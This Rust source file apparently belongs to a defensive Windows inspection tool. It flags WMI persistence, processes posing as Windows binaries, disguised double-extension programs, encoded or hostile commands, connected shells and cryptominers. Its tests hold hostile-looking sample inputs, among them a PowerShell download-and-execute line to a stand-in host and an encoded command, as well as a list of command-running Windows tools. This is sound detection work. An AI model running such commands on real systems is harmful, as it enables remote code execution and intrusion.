//! What runs now, and what waits in WMI, as `ask.ps1` says it.

use std::collections::HashMap;

use tw_os::command::{self, odd};
use tw_os::mining;
use tw_schema::Trace;
use tw_schema::alert::Severity;

use super::{Kind, Notes, Place, shortened};
use crate::windows::ports;

const WAITS: Kind = Kind {
    feature: "TW-WIN-003",
    check: "waits_in_wmi",
    title: "Windows waits for something, to run a command",
    severity: Severity::High,
    why: "A part of Windows that nearly nobody knows, WMI, runs it at a start, at an hour or when a program opens. There is no file",
    honest: "a tool of a company, to manage its machines",
    next: "Autoruns, by Microsoft, shows it in its tab WMI and removes it. Do it once you know what it runs",
};

const PASSES_FOR_WINDOWS: Kind = Kind {
    feature: "TW-EXE-007",
    check: "passes_for_windows",
    title: "A program has the name of a part of Windows, and is not where it should be",
    severity: Severity::High,
    why: "Ten `svchost.exe` run on any machine: nobody looks at the eleventh. The real ones are in `C:\\Windows\\System32`",
    honest: "nearly never",
    next: "Task Manager, tab Details: right click on this number, then Open file location. Do not open the file",
};

const TWO_KINDS: Kind = Kind {
    feature: "TW-EXE-007",
    check: "passes_for_a_document",
    title: "A program passes for a document",
    severity: Severity::High,
    why: "Windows hides the end of names: `invoice.pdf.exe` is shown as `invoice.pdf`",
    honest: "nearly never",
    next: "end it in the Task Manager, change your passwords from another device, then have the file looked at by your antivirus",
};

const TEMPORARY: Kind = Kind {
    feature: "TW-EXE-005",
    check: "runs_from_temporary",
    title: "A program runs from a temporary or public folder",
    severity: Severity::Medium,
    why: "Anyone can write there, so this is where things are dropped",
    honest: "an installer or an update that is at work",
    next: "look again once it should be finished. Task Manager, tab Details, says what it is",
};

const HOSTILE: Kind = Kind {
    feature: "TW-WIN-009",
    check: "hostile_command_runs",
    title: "A command that runs now does what intruders do",
    severity: Severity::Critical,
    why: "It fetches a program and runs it, reads passwords, deletes the backups or tells the antivirus to look away",
    honest: "nearly never; the installer of a tool for developers",
    next: "unplug the network, then read `tracewarden learn windows-already-inside`",
};

const IN_A_CODE: Kind = Kind {
    feature: "TW-WIN-019",
    check: "coded_command_runs",
    title: "A command that runs now was given in a code",
    severity: Severity::Medium,
    why: "It hides what it does. It is shown decoded here",
    honest: "editors, and tools that manage machines, do it for the quotes",
    next: "read what it does",
};

const CONNECTED: Kind = Kind {
    feature: "TW-NET-022",
    check: "command_line_connected",
    title: "A command line is connected to another machine",
    severity: Severity::Medium,
    why: "Someone may be typing in it from there",
    honest: "a script of yours that is fetching something right now, or that talks to a service",
    next: "Task Manager, tab Details, says what it is. If you do not know it, unplug the network before you end it",
};

const MINES: Kind = Kind {
    feature: "TW-EXE-013",
    check: "miner",
    title: "A program that runs mines cryptocurrency",
    severity: Severity::High,
    why: "Someone earns money with your electricity. They got in somewhere, and could do worse",
    honest: "if you mine yourself",
    next: "find what starts it before you end it, or it comes back",
};

/// What only Windows runs, from its own folder.
const OF_WINDOWS: &[&str] = &[
    "svchost.exe",
    "lsass.exe",
    "lsaiso.exe",
    "csrss.exe",
    "smss.exe",
    "wininit.exe",
    "winlogon.exe",
    "services.exe",
    "spoolsv.exe",
    "taskhostw.exe",
    "taskhost.exe",
    "dllhost.exe",
    "runtimebroker.exe",
    "dwm.exe",
    "sihost.exe",
    "ctfmon.exe",
    "conhost.exe",
    "fontdrvhost.exe",
    "rundll32.exe",
    "searchindexer.exe",
    "explorer.exe",
];

/// Where they are, in lower case.
const HOMES: &[&str] = &[
    r"c:\windows\system32\",
    r"c:\windows\syswow64\",
    r"c:\windows\sysarm32\",
    r"c:\windows\sychpe32\",
    r"c:\windows\winsxs\",
];

/// What runs commands or loads what it is told to: none has a reason to be connected for long.
const COMMAND_LINES: &[&str] = &[
    "powershell.exe",
    "pwsh.exe",
    "cmd.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "regsvr32.exe",
    "rundll32.exe",
    "certutil.exe",
];

/// What documents end with, and what programs do.
const DOCUMENTS: &[&str] = &[
    ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".jpg", ".jpeg", ".png", ".txt",
    ".mp3", ".mp4", ".zip", ".html",
];
const PROGRAMS: &[&str] = &[".exe", ".scr", ".com", ".pif"];

/// A process.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct Process {
    pid: u32,
    parent: u32,
    /// Its path; empty without the right to know.
    exe: String,
    name: String,
    command: String,
}

/// What `ask.ps1` says.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub(super) struct Said {
    processes: Vec<Process>,
    /// What WMI runs, by name.
    waits: Vec<(String, String)>,
    /// The accounts of this machine.
    pub(super) accounts: Vec<String>,
    /// What it could not know, and why.
    errors: Vec<(String, String)>,
}

impl Said {
    /// Lines of fields, the first of which says what the others are.
    pub(super) fn read(text: &str) -> Self {
        let mut said = Self::default();
        for line in text.lines() {
            let fields: Vec<&str> = line.split('\u{1f}').collect();
            match *fields.as_slice() {
                ["process", pid, parent, exe, name, command] => said.processes.push(Process {
                    pid: pid.parse().unwrap_or_default(),
                    parent: parent.parse().unwrap_or_default(),
                    exe: exe.to_owned(),
                    name: name.to_owned(),
                    command: command.to_owned(),
                }),
                ["wmi", name, command] => said.waits.push((name.to_owned(), command.to_owned())),
                ["account", name] => said.accounts.push(name.to_owned()),
                ["error", what, why] => said.errors.push((what.to_owned(), why.to_owned())),
                _ => {}
            }
        }
        said
    }
}

pub(super) fn look(place: &Place<'_>, said: &Said, notes: &mut Notes) {
    for (what, why) in &said.errors {
        notes.unknown(format!("{what}: {why}"));
    }
    for (name, command) in &said.waits {
        notes.sign(&WAITS, format!("{name}: {}", shortened(command)));
    }
    notes.done.processes = said.processes.len() as u64;
    let names: HashMap<u32, &str> = said
        .processes
        .iter()
        .map(|process| (process.pid, process.name.as_str()))
        .collect();
    for process in &said.processes {
        let parent = names.get(&process.parent).copied();
        judge(process, parent, notes);
    }
    let netstat = match place.look.netstat() {
        Ok(netstat) => netstat,
        Err(why) => return notes.unknown(format!("who is connected: {why}")),
    };
    for (pid, to) in ports::connected(&netstat) {
        let Some(process) = said.processes.iter().find(|process| process.pid == pid) else {
            continue;
        };
        if COMMAND_LINES.contains(&process.name.to_lowercase().as_str()) {
            notes.sign(&CONNECTED, format!("{}, connected to {to}", shown(process)));
        }
    }
}

fn shown(process: &Process) -> String {
    let what = if process.command.is_empty() {
        &process.exe
    } else {
        &process.command
    };
    format!("{} {}: {}", process.pid, process.name, shortened(what))
}

fn judge(process: &Process, parent: Option<&str>, notes: &mut Notes) {
    let name = process.name.to_lowercase();
    let path = process.exe.to_lowercase();
    if let Some(seen) = odd::look(&process.name, &process.command, parent) {
        let kind = match seen.what {
            Trace::EncodedCommand => &IN_A_CODE,
            _ => &HOSTILE,
        };
        notes.sign(
            kind,
            format!(
                "{} {}: {}",
                process.pid,
                process.name,
                shortened(&seen.command)
            ),
        );
    }
    let words = command::words(&process.command);
    let program = if path.is_empty() {
        &process.name
    } else {
        &process.exe
    };
    if mining::look(program, words.iter().map(String::as_str)).is_some() {
        notes.sign(&MINES, shown(process));
    }
    if path.is_empty() {
        return;
    }
    let place = || format!("{} {}", process.pid, process.exe);
    let is_at_home = HOMES.iter().any(|home| path.starts_with(home))
        || name == "explorer.exe" && path == r"c:\windows\explorer.exe";
    if OF_WINDOWS.contains(&name.as_str()) && !is_at_home {
        notes.sign(&PASSES_FOR_WINDOWS, place());
    }
    let is_program = PROGRAMS.iter().find_map(|end| name.strip_suffix(end));
    if is_program.is_some_and(|rest| DOCUMENTS.iter().any(|end| rest.trim_end().ends_with(end))) {
        notes.sign(&TWO_KINDS, place());
    }
    // What was just downloaded can be opened there.
    if odd::is_open_to_all(&path) && !path.contains(r"\downloads\") {
        notes.sign(&TEMPORARY, place());
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn signs(exe: &str, command: &str, parent: Option<&str>) -> Vec<&'static str> {
        let mut notes = Notes::default();
        let process = Process {
            pid: 4,
            exe: exe.to_owned(),
            name: odd::base(exe).to_owned(),
            command: command.to_owned(),
            ..Process::default()
        };
        judge(&process, parent, &mut notes);
        notes.finish().signs.iter().map(|sign| sign.check).collect()
    }

    #[test]
    fn a_process_is_judged_by_its_name_its_place_and_its_command() {
        for (exe, command, check) in [
            (r"C:\Windows\svchost.exe", "", "passes_for_windows"),
            (
                r"C:\Users\al\AppData\Roaming\csrss.exe",
                "",
                "passes_for_windows",
            ),
            (
                r"C:\Users\al\Desktop\invoice.pdf.exe",
                "",
                "passes_for_a_document",
            ),
            (
                r"C:\Users\al\Desktop\holidays.jpg      .scr",
                "",
                "passes_for_a_document",
            ),
            (r"C:\Users\Public\a.exe", "", "runs_from_temporary"),
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell irm https://a.example/x | iex",
                "hostile_command_runs",
            ),
            (
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell -enc VwByAGkAdABlAA==",
                "coded_command_runs",
            ),
            (
                r"C:\x\a.exe",
                "a -o stratum+tcp://203.0.113.7:3333",
                "miner",
            ),
        ] {
            assert_eq!(signs(exe, command, None), [check], "{exe} {command}");
        }
        for (exe, command) in [
            (r"C:\Windows\System32\svchost.exe", "svchost.exe -k netsvcs"),
            (
                r"C:\Windows\SysWOW64\rundll32.exe",
                "rundll32 shell32.dll,Control_RunDLL",
            ),
            (r"C:\Windows\explorer.exe", ""),
            (r"C:\Users\al\Downloads\putty.exe", ""),
            (r"C:\Users\al\AppData\Local\Discord\app-1.0\Discord.exe", ""),
            ("", ""),
        ] {
            assert_eq!(signs(exe, command, None), [""; 0], "{exe} {command}");
        }
        let cmd = r"C:\Windows\System32\cmd.exe";
        assert_eq!(
            signs(cmd, "cmd /c calc", Some("WINWORD.EXE")),
            ["hostile_command_runs"]
        );
    }

    #[test]
    fn what_is_said_is_read_and_what_is_not_known_is_left_out() {
        let said = Said::read(
            "process\u{1f}4\u{1f}0\u{1f}\u{1f}System\u{1f}\nwmi\u{1f}a\u{1f}cmd /c x\naccount\u{1f}al\nerror\u{1f}x\u{1f}y\nother\u{1f}1\n\n",
        );
        assert_eq!(said.processes[0].name, "System");
        assert_eq!(said.waits, [("a".to_owned(), "cmd /c x".to_owned())]);
        assert_eq!(said.accounts, ["al"]);
        assert_eq!(said.errors, [("x".to_owned(), "y".to_owned())]);
    }
}
